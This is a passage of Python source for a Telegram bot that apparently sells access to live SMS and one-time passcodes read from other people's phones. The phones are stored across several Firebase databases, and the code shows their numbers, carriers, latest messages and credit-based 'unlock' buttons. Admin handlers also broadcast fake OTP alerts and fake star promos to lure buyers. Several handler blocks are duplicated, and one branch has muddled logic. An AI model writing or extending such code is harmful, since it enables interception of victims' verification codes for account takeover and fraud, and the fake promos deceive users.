            return

        if data == "admin_promo_hub" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            await safe_edit(query, admin_promo_hub_text(), reply_markup=build_admin_promo_hub_keyboard())
            return

        if data == "admin_promo_instant" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            all_apps_list = list(APP_CONFIGS) + [{"key": ak, "name": ad["name"]} for ak, ad in CUSTOM_APPS.items()]
            chosen_app = random.choice(all_apps_list) if all_apps_list else {"key": "telegram", "name": "Telegram"}
            await query.answer("⚡ Sending Instant Random Promo...", show_alert=False)
            ok, res_txt = await execute_fake_otp_promo(ctx.bot, chat_id, chosen_app["key"], chosen_app["name"], "random")
            kb_res = InlineKeyboardMarkup([
                [InlineKeyboardButton("⚡ Send Another Instant", callback_data="admin_promo_instant", icon_custom_emoji_id="5215565820473684787")],
                [InlineKeyboardButton("🔙 Back to Promo Hub", callback_data="admin_promo_hub", icon_custom_emoji_id="5967619945532494648")]
            ])
            await safe_edit(query, res_txt, reply_markup=kb_res)
            return

        if data == "admin_promo_toggle_auto" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            AUTO_PROMO_ENABLED = not AUTO_PROMO_ENABLED
            await save_data_async()
            st = "ENABLED (Broadcasting)" if AUTO_PROMO_ENABLED else "DISABLED (Paused)"
            await query.answer(f"Auto Promo is now {st}!", show_alert=True)
            await safe_edit(query, admin_promo_hub_text(), reply_markup=build_admin_promo_hub_keyboard())
            return

        if data == "admin_promo_interval_menu" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            int_txt = (
                f'<tg-emoji emoji-id="5215394081911351762">⏱</tg-emoji> <b>SELECT AUTO PROMO INTERVAL</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Current Interval: <b>Every {AUTO_PROMO_INTERVAL_MINS} minutes</b>\n\n"
                f"Choose how often the bot broadcasts a fake OTP alert to group (<code>{OTP_LOG_GROUP_ID}</code>):"
            )
            await safe_edit(query, int_txt, reply_markup=build_admin_promo_interval_keyboard())
            return

        if data.startswith("admin_promo_set_interval:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            m_val = int(data.split(":", 1)[1])
            AUTO_PROMO_INTERVAL_MINS = m_val
            await save_data_async()
            await query.answer(f"✅ Interval set to {m_val} minutes!", show_alert=True)
            await safe_edit(query, admin_promo_hub_text(), reply_markup=build_admin_promo_hub_keyboard())
            return

        if data == "admin_promo_set_group" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "set_otp_log_group"}
            prompt = (
                f'<tg-emoji emoji-id="5411231181721070461">🎯</tg-emoji> <b>SET PROMO &amp; LOG GROUP ID</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Current Target Group ID: <code>{OTP_LOG_GROUP_ID}</code>\n\n"
                f"<i>Send the new numeric Telegram Group/Channel ID in the chat (e.g. <code>-1003864910554</code>):</i>\n\n"
                f"Send <code>/cancel</code> to abort."
            )
            await safe_edit(query, prompt, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="admin_promo_hub")]]))
            return

        if data == "admin_fake_hype_menu" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {
                "action": "fake_hype_userid",
            }
            quick_kb = InlineKeyboardMarkup([
                [
                    InlineKeyboardButton(f"Tag Me (10 ⭐)", callback_data=f"admin_fake_hype_do:{chat_id}:10"),
                    InlineKeyboardButton(f"Tag Me (50 ⭐)", callback_data=f"admin_fake_hype_do:{chat_id}:50"),
                ],
                [
                    InlineKeyboardButton("Random User (10 ⭐)", callback_data="admin_fake_hype_do:random:10"),
                    InlineKeyboardButton("Random User (50 ⭐)", callback_data="admin_fake_hype_do:random:50"),
                ],
                [
                    InlineKeyboardButton("Cancel", callback_data="admin_fake_otp_menu", icon_custom_emoji_id="5967619945532494648")
                ]
            ])
            prompt = (
                f'<tg-emoji emoji-id="5368689436164923360">⭐</tg-emoji> <b>STAR HYPE PROMO GENERATOR</b>\n'
                f'━━━━━━━━━━━━━━━━━━\n'
                f'👤 <b>Enter User ID or Username to tag in Hype alert:</b>\n\n'
                f'• Send User ID (e.g. <code>{chat_id}</code>)\n'
                f'• Or send Username (e.g. <code>@CxcMod</code>)\n\n'
                f'<i>Or tap a quick option below:</i>'
            )
            await safe_edit(query, prompt, reply_markup=quick_kb)
            return

        if data.startswith("admin_fake_hype_do:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            parts = data.split(":")
            target_in = parts[1]
            stars = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 10
            pending_action.pop(chat_id, None)

            await query.answer("⏳ Sending Star Hype Promo...", show_alert=False)
            ok, res_text = await execute_fake_hype_promo(ctx.bot, chat_id, target_in, stars_count=stars)
            kb_done = InlineKeyboardMarkup([
                [InlineKeyboardButton("Send Another Promo", callback_data="admin_fake_otp_menu", icon_custom_emoji_id="5215565820473684787")],
                [InlineKeyboardButton("Back to Admin", callback_data="admin_refresh", icon_custom_emoji_id="5967619945532494648")]
            ])
            await safe_edit(query, res_text, reply_markup=kb_done)
            return

        if data == "leaderboard_refresh":
            text_lb, kb_lb = build_leaderboard_text_and_kb(bot_token, chat_id)
            await safe_edit(query, text_lb, reply_markup=kb_lb)
            await query.answer("✅ Leaderboard refreshed!", show_alert=False)
            return

        if data == "admin_services_stock" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            await safe_edit(query, admin_services_stock_text(), reply_markup=build_admin_services_stock_keyboard())
            return

        if data.startswith("admin_toggle_stock:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            app_to_toggle = data.split(":", 1)[1]
            app_n = APP_NAMES.get(app_to_toggle, app_to_toggle)
            if app_to_toggle in DISABLED_APPS:
                DISABLED_APPS.remove(app_to_toggle)
                ans_msg = f"✅ {app_n} is now ENABLED! Numbers in stock."
            else:
                DISABLED_APPS.add(app_to_toggle)
                ans_msg = f"🔴 {app_n} is now DISABLED! Marked Out of Stock."
            await save_data_async()
            await query.answer(ans_msg, show_alert=True)
            await safe_edit(query, admin_services_stock_text(), reply_markup=build_admin_services_stock_keyboard())
            return

        if data == "admin_stock_enable_all" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            DISABLED_APPS.clear()
            await save_data_async()
            await query.answer("✅ All services ENABLED and marked In Stock!", show_alert=True)
            await safe_edit(query, admin_services_stock_text(), reply_markup=build_admin_services_stock_keyboard())
            return

        if data == "admin_promo_hub" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            await safe_edit(query, admin_promo_hub_text(), reply_markup=build_admin_promo_hub_keyboard())
            return

        if data == "admin_promo_instant" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            all_apps_list = list(APP_CONFIGS) + [{"key": ak, "name": ad["name"]} for ak, ad in CUSTOM_APPS.items()]
            chosen_app = random.choice(all_apps_list) if all_apps_list else {"key": "telegram", "name": "Telegram"}
            await query.answer("⚡ Sending Instant Random Promo...", show_alert=False)
            ok, res_txt = await execute_fake_otp_promo(ctx.bot, chat_id, chosen_app["key"], chosen_app["name"], "random")
            kb_res = InlineKeyboardMarkup([
                [InlineKeyboardButton("⚡ Send Another Instant", callback_data="admin_promo_instant", icon_custom_emoji_id="5215565820473684787")],
                [InlineKeyboardButton("🔙 Back to Promo Hub", callback_data="admin_promo_hub", icon_custom_emoji_id="5967619945532494648")]
            ])
            await safe_edit(query, res_txt, reply_markup=kb_res)
            return

        if data == "admin_promo_toggle_auto" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            AUTO_PROMO_ENABLED = not AUTO_PROMO_ENABLED
            await save_data_async()
            st = "ENABLED (Broadcasting)" if AUTO_PROMO_ENABLED else "DISABLED (Paused)"
            await query.answer(f"Auto Promo is now {st}!", show_alert=True)
            await safe_edit(query, admin_promo_hub_text(), reply_markup=build_admin_promo_hub_keyboard())
            return

        if data == "admin_promo_interval_menu" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            int_txt = (
                f'<tg-emoji emoji-id="5215394081911351762">⏱</tg-emoji> <b>SELECT AUTO PROMO INTERVAL</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Current Interval: <b>Every {AUTO_PROMO_INTERVAL_MINS} minutes</b>\n\n"
                f"Choose how often the bot broadcasts a fake OTP alert to group (<code>{OTP_LOG_GROUP_ID}</code>):"
            )
            await safe_edit(query, int_txt, reply_markup=build_admin_promo_interval_keyboard())
            return

        if data.startswith("admin_promo_set_interval:") and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            m_val = int(data.split(":", 1)[1])
            AUTO_PROMO_INTERVAL_MINS = m_val
            await save_data_async()
            await query.answer(f"✅ Interval set to {m_val} minutes!", show_alert=True)
            await safe_edit(query, admin_promo_hub_text(), reply_markup=build_admin_promo_hub_keyboard())
            return

        if data == "admin_promo_set_group" and (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS):
            pending_action[chat_id] = {"action": "set_otp_log_group"}
            prompt = (
                f'<tg-emoji emoji-id="5411231181721070461">🎯</tg-emoji> <b>SET PROMO &amp; LOG GROUP ID</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Current Target Group ID: <code>{OTP_LOG_GROUP_ID}</code>\n\n"
                f"<i>Send the new numeric Telegram Group/Channel ID in the chat (e.g. <code>-1003864910554</code>):</i>\n\n"
                f"Send <code>/cancel</code> to abort."
            )
            await safe_edit(query, prompt, reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Cancel", callback_data="admin_promo_hub")]]))
            return

        if data.startswith("dev_disconnect:"):
            dev_id = data.split(":", 1)[1]
            PAUSED_USERS.add(chat_id)
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            await query.answer("⏸ Device Disconnected! OTP forwarding stopped.", show_alert=True)
            if query.message and query.message.text and ("LIVE SMS" in query.message.text or "Connected Device" in query.message.text or "Selected Device" in query.message.text or "DEVICE  (ONLINE)" in query.message.text):
                if query.message.reply_markup:
                    new_kb = []
                    for row in query.message.reply_markup.inline_keyboard:
                        new_row = []
                        for b in row:
                            if b.callback_data and b.callback_data.startswith("dev_disconnect:"):
                                new_row.append(InlineKeyboardButton("Reconnect", callback_data=f"dev_reconnect:{dev_id}", style="primary", icon_custom_emoji_id="5215522595922779944"))
                            else:
                                new_row.append(b)
                        new_kb.append(new_row)
                    try:
                        await query.edit_message_reply_markup(reply_markup=InlineKeyboardMarkup(new_kb))
                    except Exception:
                        pass
                return
            text_out, kb = build_my_devices_text(chat_id)
            await safe_edit(query, text_out, reply_markup=kb)
            return

        if data.startswith("dev_reconnect:"):
            dev_id = data.split(":", 1)[1]
            PAUSED_USERS.discard(chat_id)
            user_focus.setdefault(bot_token, {})[chat_id] = dev_id
            await query.answer("▶️ Device Reconnected! Live OTP alerts re-enabled.", show_alert=True)
            if query.message and query.message.text and ("LIVE SMS" in query.message.text or "Connected Device" in query.message.text or "Selected Device" in query.message.text or "DEVICE  (ONLINE)" in query.message.text):
                if query.message.reply_markup:
                    new_kb = []
                    for row in query.message.reply_markup.inline_keyboard:
                        new_row = []
                        for b in row:
                            if b.callback_data and b.callback_data.startswith("dev_reconnect:"):
                                new_row.append(InlineKeyboardButton("Disconnect", callback_data=f"dev_disconnect:{dev_id}", style="primary", icon_custom_emoji_id="5967619945532494648"))
                            else:
                                new_row.append(b)
                        new_kb.append(new_row)
                    try:
                        await query.edit_message_reply_markup(reply_markup=InlineKeyboardMarkup(new_kb))
                    except Exception:
                        pass
                return
            text_out, kb = build_my_devices_text(chat_id)
            await safe_edit(query, text_out, reply_markup=kb)
            return

        if data.startswith("fwd_disconnect:"):
            dev_id = data.split(":", 1)[1]
            PAUSED_USERS.add(chat_id)
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            await query.answer("⏸ Device Disconnected! Iss device se ab OTP nahi aayega.", show_alert=True)
            if query.message and query.message.reply_markup:
                new_kb = []
                for row in query.message.reply_markup.inline_keyboard:
                    new_row = []
                    for b in row:
                        if b.callback_data and b.callback_data.startswith("fwd_disconnect:"):
                            new_row.append(InlineKeyboardButton("Reconnect", callback_data=f"fwd_reconnect:{dev_id}", style="primary", icon_custom_emoji_id="5215522595922779944"))
                        else:
                            new_row.append(b)
                    new_kb.append(new_row)
                try:
                    await query.edit_message_reply_markup(reply_markup=InlineKeyboardMarkup(new_kb))
                except Exception:
                    pass
            return

        if data.startswith("fwd_reconnect:"):
            dev_id = data.split(":", 1)[1]
            PAUSED_USERS.discard(chat_id)
            user_focus.setdefault(bot_token, {})[chat_id] = dev_id
            await query.answer("▶️ Device Reconnected! Live OTP alerts re-enabled.", show_alert=True)
            if query.message and query.message.reply_markup:
                new_kb = []
                for row in query.message.reply_markup.inline_keyboard:
                    new_row = []
                    for b in row:
                        if b.callback_data and b.callback_data.startswith("fwd_reconnect:"):
                            new_row.append(InlineKeyboardButton("Disconnect", callback_data=f"fwd_disconnect:{dev_id}", style="primary", icon_custom_emoji_id="5967619945532494648"))
                        else:
                            new_row.append(b)
                    new_kb.append(new_row)
                try:
                    await query.edit_message_reply_markup(reply_markup=InlineKeyboardMarkup(new_kb))
                except Exception:
                    pass
            return

        if data == "my_devices":
            text_out, kb = build_my_devices_text(chat_id)
            await safe_edit(query, text_out, reply_markup=kb)
            return

        if data == "referral_info":
            text_out, kb = build_referral_info_text(chat_id)
            await safe_edit(query, text_out, reply_markup=kb)
            return

        if data == "cmd_search_inline":
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            pending_action[chat_id] = {"action": "search_number"}
            await safe_edit(query,
                "<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
                f'<b>┃       <tg-emoji emoji-id="5206473031110631274">🔎</tg-emoji> SEARCH NUMBER        ┃</b>\n'
                "<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
                "Type the mobile number or partial number you want to find across all Firebases:\n\n"
                "Example:\n<code>9876543210</code>\n\n"
                f'<tg-emoji emoji-id="5967619945532494648">❌</tg-emoji> <b>Cancel:</b> <code>/cancel</code>',
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("Back to Menu", callback_data="home")]])
            )
            return

        if data == "home":
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            pending_action.pop(chat_id, None)
            text_out = build_app_menu_text(chat_id)
            kb = build_app_menu_keyboard(is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS, chat_id=chat_id)
            await safe_edit(query, text_out, reply_markup=kb)
            return

        if data.startswith("pg:"):
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            page = int(data[3:])
            all_devs = await get_all_devices(bot_token)
            devices = await get_devices_for_user(bot_token, chat_id)
            tot = len(all_devs)
            onl = sum(1 for d in all_devs if d.status == "online" and d.has_sms)
            await safe_edit(query, device_list_header(devices, page, chat_id, total_devices=tot, online_devices=onl), reply_markup=device_list_keyboard(devices, page, chat_id))
            return

        if data == "online" or data.startswith("onl:"):
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            page = 0
            if data.startswith("onl:"):
                try: page = int(data[4:])
                except: page = 0
            all_devs = await get_all_devices(bot_token)
            devices = await get_devices_for_user(bot_token, chat_id)
            online = [d for d in devices if d.status == "online" and d.has_sms and d.numbers and any(len(re.sub(r'\D', '', n)) >= 6 for n in d.numbers)]
            tot = len(all_devs)
            onl = len(online)
            rate_line = (
                f'<tg-emoji emoji-id="5406756500108501710">🆓</tg-emoji> <b>Rate:</b> <code>FREE</code> (Max {get_user_daily_limit(chat_id)} Devices/Day, 30 Mins) | <b>Credit:</b> <code>10 Credits / 1 Hour</code>\n'
                if FREE_BOT_MODE else
                f'<tg-emoji emoji-id="5039789890133296083">💰</tg-emoji> <b>Rate:</b> <code>{DEVICE_COST} Credits</code> / 1 Hour per Device\n'
            )
            await safe_edit(
                query,
                f"<b>┏━━━━━━━━━━━━━━━━━━━━━━━━┓</b>\n"
                f'<b>┃       <tg-emoji emoji-id="5311999866472261818">🟩</tg-emoji> ONLINE NUMBERS        ┃</b>\n'
                f"<b>┗━━━━━━━━━━━━━━━━━━━━━━━━┛</b>\n\n"
                f'<tg-emoji emoji-id="5042290883949495533">📊</tg-emoji> <b>Devices Overview:</b>\n'
                f'• <tg-emoji emoji-id="5291775776008461987">📱</tg-emoji> <b>Total Devices :</b> <code>{tot}</code>\n'
                f'• <tg-emoji emoji-id="5384072540140365037">✅</tg-emoji> <b>Online Now    :</b> <code>{onl}</code>\n'
                f'• <tg-emoji emoji-id="6053273602143293812">💥</tg-emoji> <b>Offline        :</b> <code>{max(0, tot - onl)}</code>\n\n'
                f"{rate_line}"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f'<tg-emoji emoji-id="6311795728163280729">👉</tg-emoji> <b>Tap any device below to connect:</b>',
                reply_markup=online_only_keyboard(devices, page, chat_id)
            )
            return

        if data == "dev_busy" or data.startswith("dev_busy"):
            await query.answer("ℹ️ Opening Live SMS...", show_alert=False)
            return

        if data.startswith("dev_used:"):
            data = f"msgs:{data[9:]}"

        if data.startswith("cp:"):
            await query.answer(f"✅ OTP: {data[3:]}", show_alert=True)
            return

        devices = await get_all_devices(bot_token)

        if data.startswith("sim_pick:"):
            user_focus.setdefault(bot_token, {}).pop(chat_id, None)
            op_pick = data[9:]
            devices_for_user = await get_devices_for_user(bot_token, chat_id)
            if op_pick == "Any":
                candidates = [
                    d for d in devices_for_user
                    if d.status == "online" and d.has_sms and d.numbers and any(len(re.sub(r'\D', '', n)) >= 6 for n in d.numbers)
                ]
            else:
                candidates = []
                for d in devices_for_user:
                    if d.status == "online" and d.has_sms and d.numbers and any(len(re.sub(r'\D', '', n)) >= 6 for n in d.numbers):
                        num = d.numbers[0]
                        op = d.get_operator(num=num, slot=0) if hasattr(d, "get_operator") else ""
                        if not op and num:
                            op = detect_carrier_from_number(num)
                        if op == op_pick:
                            candidates.append(d)
            if not candidates:
                await query.answer(f"❌ No {op_pick} devices with active numbers available right now!", show_alert=True)
                return
            chosen = await find_verified_fresh_device(candidates, max_check=6)
            if not chosen and candidates:
                chosen = candidates[0]
            if not chosen:
                await query.answer(f"❌ No fresh {op_pick} devices available right now!", show_alert=True)
                return
            data = f"sel:{chosen.id}"

        if data.startswith("dev_next:"):
            from_dev_id = data[9:]
            devices_for_user = await get_devices_for_user(bot_token, chat_id)
            cur_idx = -1
            try:
                cur_idx = next(i for i, d in enumerate(devices_for_user) if d.id == from_dev_id)
            except Exception:
                pass
            next_slice = devices_for_user[cur_idx + 1 :] if cur_idx >= 0 else devices_for_user
            next_candidates = [
                d for d in next_slice
                if d.status == "online" and d.has_sms and d.numbers and any(len(re.sub(r'\D', '', n)) >= 6 for n in d.numbers)
            ]
            if not next_candidates:
                next_candidates = [
                    d for d in devices_for_user
                    if d.status == "online" and d.has_sms and d.numbers and any(len(re.sub(r'\D', '', n)) >= 6 for n in d.numbers)
                ]
            chosen = await find_verified_fresh_device(next_candidates, max_check=6)
            if not chosen and next_candidates:
                chosen = next_candidates[0]
            if chosen:
                data = f"sel:{chosen.id}"
            else:
                data = "home"
                chosen = next_candidates[0]
            if chosen:
                data = f"sel:{chosen.id}"
            else:
                data = "home"

        if data.startswith("sel:"):
            dev_id = data[4:]
            device = next((d for d in devices if d.id == dev_id), None)
            if not device:
                await query.answer("❌ Device not found!", show_alert=True)
                return

            if device.status != "online" or not device.has_sms:
                await query.answer("⚠️ This device has no active SMS / OTP! Please select another device.", show_alert=True)
                return

            cleanup_expired_sessions()
            now = time.time()
            sess = DEVICE_SESSIONS.get(chat_id)
            is_active = bool(sess and sess.get("device_id") == dev_id and now < sess.get("expires_at", 0))

            # Only focus for live forwarding if user ALREADY has an active live session!
            # Live SMS forwarding ONLY starts when user taps the "Live SMS Read" button!
            if is_active and chat_id not in PAUSED_USERS:
                user_focus.setdefault(bot_token, {})[chat_id] = dev_id
            else:
                user_focus.setdefault(bot_token, {}).pop(chat_id, None)

            ACTIVE_DEVICE_MAP[dev_id] = device
            status_str = f'<tg-emoji emoji-id="5375177250553487549">🌐</tg-emoji> <b>Status:</b> <tg-emoji emoji-id="5215522595922779944">🟢</tg-emoji> Online'
            bat_str = f'<tg-emoji emoji-id="5318941109148219631">🔋</tg-emoji> <b>Battery:</b>  {device.battery}% | <tg-emoji emoji-id="5990011753235225264">🗄</tg-emoji> <b>Server:</b> <code>{device.db_tag}</code>'

            if not device.numbers:
                try:
                    for endpoint in (f"All_Users/simDetails/{dev_id}", f"user_data/{dev_id}", f"clients/{dev_id}"):
                        extra_data = await fb_get(endpoint, device.base_url)
                        if isinstance(extra_data, dict):
                            found, found_ops = extract_device_sim_info(extra_data)
                            if found:
                                device.numbers = found[:2]
                                device.merge_operators(found_ops)
                                break
                except Exception:
                    pass

            if not device.numbers:
                try:
                    recent = await fb_get(f"{device.sms_path}", device.base_url)
                    if isinstance(recent, dict):
                        for m_id, m_val in list(recent.items())[-5:]:
                            if isinstance(m_val, dict):
                                target = detect_sms_target_number(m_val, [])
                                if target and target != "N/A":
                                    n = fmt_num(target)
                                    if n and n not in device.numbers and len(device.numbers) < 2:
                                        device.numbers.append(n)
                                        op_sms = detect_carrier_from_sms(m_val) or detect_carrier_from_number(n)
                                        if op_sms:
                                            device.merge_operators({"slots": [op_sms], "numbers": {n: op_sms}})
                except Exception:
                    pass

            device.numbers = device.numbers[:2]

            for i, num in enumerate(device.numbers):
                op = device.get_operator(num=num, slot=i)
                if not op:
                    c_op = detect_carrier_from_number(num)
                    if c_op:
                        device.merge_operators({"slots": [c_op], "numbers": {num: c_op}})

            sim_lines = ""
            if device.numbers:
                for i, num in enumerate(device.numbers, 1):
                    op = device.get_operator(num=num, slot=i-1) if hasattr(device, "get_operator") else ""
                    if not op:
                        op = detect_carrier_from_number(num)
                    lbl = f"{op} Number" if op else f"SIM {i} Number"
                    sim_lines += f'<tg-emoji emoji-id="6224064230799185624">🟩</tg-emoji> <b>{lbl}:</b> <code>{num}</code>\n'
            else:
                op = device.get_operator(slot=0) if hasattr(device, "get_operator") else ""
                lbl = f"{op} Line (Active)" if op else "Active Line"
                sim_lines = f'<tg-emoji emoji-id="6224064230799185624">🟩</tg-emoji> <b>SIM Slot:</b> <code>{lbl}</code>\n'

            is_admin_user = (is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS)
            if is_admin_user:
                access_val = "(Admin Unlimited Access)"
                sms_btn = InlineKeyboardButton("📩 Live SMS & OTPs (Admin)", callback_data=f"msgs:{dev_id}", icon_custom_emoji_id="5260291556899831755", style="primary")
            elif is_active:
                left_secs = max(0, int(sess["expires_at"] - now))
                left_mins = left_secs // 60
                hours = left_mins // 60
                mins = left_mins % 60
                session_str = f"{hours}h {mins}m left" if hours else f"{mins}m left"
                plan_name = "Free 30 Mins Plan" if sess.get("is_free") else "1 Hour Credit Plan"
                access_val = f"({session_str} - {plan_name})"
                sms_btn = InlineKeyboardButton(f"📩 Live SMS Read ({session_str})", callback_data=f"msgs:{dev_id}", icon_custom_emoji_id="5260291556899831755", style="primary")
            elif FREE_BOT_MODE:
                user_free = get_user_free_usage(chat_id)
                used_devs = user_free.get("devices", [])
                used_cnt = len(used_devs)
                daily_limit = get_user_daily_limit(chat_id)
                user_data = users_db.setdefault(chat_id, {})
                bal = user_data.get("coins", 0)
                if dev_id in used_devs or used_cnt < daily_limit:
                    access_val = f"(Free 30 Mins Access Available - {used_cnt}/{daily_limit} Used Today)"
                    sms_btn = InlineKeyboardButton("Live SMS Read", callback_data=f"msgs:{dev_id}", icon_custom_emoji_id="5260291556899831755", style="primary")
                else:
                    access_val = f"(Quota Exhausted - 10 Credits/Hour, Balance: {bal})"
                    sms_btn = InlineKeyboardButton("Unlock Live SMS", callback_data=f"pay_dev:{dev_id}", icon_custom_emoji_id="5260291556899831755", style="primary")
            else:
                user_data = users_db.setdefault(chat_id, {})
                bal = user_data.get("coins", 0)
                access_val = f"({DEVICE_COST} Credits / 1 Hour Access - Balance: {bal})"
                sms_btn = InlineKeyboardButton(f"🔓 Unlock Live SMS & OTPs ({DEVICE_COST} Credits)", callback_data=f"pay_dev:{dev_id}", icon_custom_emoji_id="5260291556899831755", style="primary")

            info_text = (device.device_info or "").strip()
            if not info_text:
                info_text = f"Model: {device.name}\nDevice Name: {device.name}\nDevice ID: {device.id}"
            clean_info = html.escape(info_text)

            last_sms_preview = ""
            try:
                smss_preview = await asyncio.wait_for(get_device_sms(device, limit=2), timeout=2.5)
                if smss_preview:
                    latest = smss_preview[0]
                    body_p = latest.get("body") or latest.get("message") or latest.get("text") or ""
                    sender_p = latest.get("sender") or latest.get("from") or latest.get("address") or "?"
                    date_str_p, time_str_p, rel_str_p, pts_p = parse_sms_datetime(latest)
                    if pts_p:
                        device.timestamp = int(pts_p * 1000)
                        if (now - pts_p) > 48 * 3600:
                            device.status = "offline"
                    last_sms_preview = (
                        f'<blockquote expandable>\n<tg-emoji emoji-id="5253742260054409879">📬</tg-emoji> <b>Latest Received SMS:</b>\n'
                        f'<tg-emoji emoji-id="5368689436164923360">👤</tg-emoji> <b>From:</b> <code>{html.escape(str(sender_p))}</code>\n'
                        f'⏰ <b>Time:</b> {rel_str_p} ({date_str_p} {time_str_p} IST)\n'
                        f'<tg-emoji emoji-id="5217665157538270880">💬</tg-emoji> <b>Message:</b>\n'
                        f'{html.escape(body_p[:350])}</blockquote>\n\n'
                    )
            except Exception:
                pass

            notice_block = (
                f'<blockquote expandable><tg-emoji emoji-id="5424972470023104089">🔥</tg-emoji> <b>100% Fresh Online Device:</b>\n'
                f'This device is online and actively receiving real-time SMS &amp; OTPs.\n'
                f'Tap the button below to view all live OTPs incoming to this phone!</blockquote>\n\n'
            )

            text = (
                f'<tg-emoji emoji-id="5967507030842283316">🤪</tg-emoji> <b>DEVICE  (ONLINE)</b>\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f'<tg-emoji emoji-id="5994298220790944830">📱</tg-emoji> <b>Model Name:</b> {html.escape(device.name)}\n'
                f'<tg-emoji emoji-id="5375177250553487549">🌐</tg-emoji> <b>Status:</b> <tg-emoji emoji-id="5215522595922779944">🟢</tg-emoji> Fresh Realtime Online\n'
                f'<tg-emoji emoji-id="5318941109148219631">🔋</tg-emoji> <b>Battery:</b>  {device.battery}% \n'
                f'<tg-emoji emoji-id="5990011753235225264">🗄</tg-emoji> <b>Server:</b> {device.db_tag}\n'
                f"{sim_lines}"
                f'<tg-emoji emoji-id="5296482716567495148">⌛</tg-emoji> <b>Active Access:</b> {access_val}\n'
                f"━━━━━━━━━━━━━━━━━━\n"
                f'<tg-emoji emoji-id="6296577138615125756">✅</tg-emoji> <b>Device Information:</b>\n'
                f"{clean_info}\n\n"
                f"{last_sms_preview}"
                f"{notice_block}"
                f'<tg-emoji emoji-id="6314152643006569537">👇</tg-emoji> <b>Tap the button below to view live SMS &amp; OTPs:</b>'
            )

            # Find next and previous device in fresh devices list with valid numbers
            devices_for_user = await get_devices_for_user(bot_token, chat_id)
            valid_user_devices = [
                d for d in devices_for_user
                if d.status == "online" and d.has_sms and d.numbers and any(len(re.sub(r"\D", "", n)) >= 6 for n in d.numbers)
            ]
            cur_idx = -1
            try:
                cur_idx = next(i for i, d in enumerate(valid_user_devices) if d.id == dev_id)
            except Exception:
                pass

            prev_dev_id = None
            if cur_idx > 0:
                prev_dev_id = valid_user_devices[cur_idx - 1].id

            btn_rows = [[sms_btn]]
            
            # Next/Prev device change buttons
            nav_dev_row = []
            if prev_dev_id:
                nav_dev_row.append(InlineKeyboardButton("Prev Device", callback_data=f"sel:{prev_dev_id}"))
            nav_dev_row.append(InlineKeyboardButton("Next Device", callback_data=f"dev_next:{dev_id}"))
            btn_rows.append(nav_dev_row)

            # ONLY ADMIN CAN DELETE DEVICE
            if is_admin or chat_id in ADMIN_IDS or chat_id in HIDDEN_ADMIN_IDS:
                btn_rows.append([InlineKeyboardButton("Delete This Device", callback_data=f"admin_del_one:{dev_id}", style="danger")])
            
            # Disconnect/Reconnect button side-by-side with Refresh (style="primary")
            if is_active:
                if chat_id in PAUSED_USERS:
                    dis_btn = InlineKeyboardButton("Reconnect", callback_data=f"dev_reconnect:{dev_id}", style="primary", icon_custom_emoji_id="5215522595922779944")
                else:
                    dis_btn = InlineKeyboardButton("Disconnect", callback_data=f"dev_disconnect:{dev_id}", style="primary", icon_custom_emoji_id="5967619945532494648")
                btn_rows.append([
                    InlineKeyboardButton("Refresh", callback_data=f"sel:{dev_id}", icon_custom_emoji_id="5370715282044100355", style="primary"),
                    dis_btn
                ])
                btn_rows.append([
                    InlineKeyboardButton("Back to Menu", callback_data="home", icon_custom_emoji_id="5967619945532494648", style="primary")
                ])
            else:
                btn_rows.append([
                    InlineKeyboardButton("Refresh", callback_data=f"sel:{dev_id}", icon_custom_emoji_id="5370715282044100355", style="primary"),
                    InlineKeyboardButton("Back to Menu", callback_data="home", icon_custom_emoji_id="5967619945532494648", style="primary")
                ])
            kb = InlineKeyboardMarkup(btn_rows)
            await safe_edit(query, text, reply_markup=kb)
            return

        if data.startswith("msgs:") or data.startswith("pay_dev:"):
            is_pay_request = data.startswith("pay_dev:")
            dev_id = data[8:] if is_pay_request else data[5:]
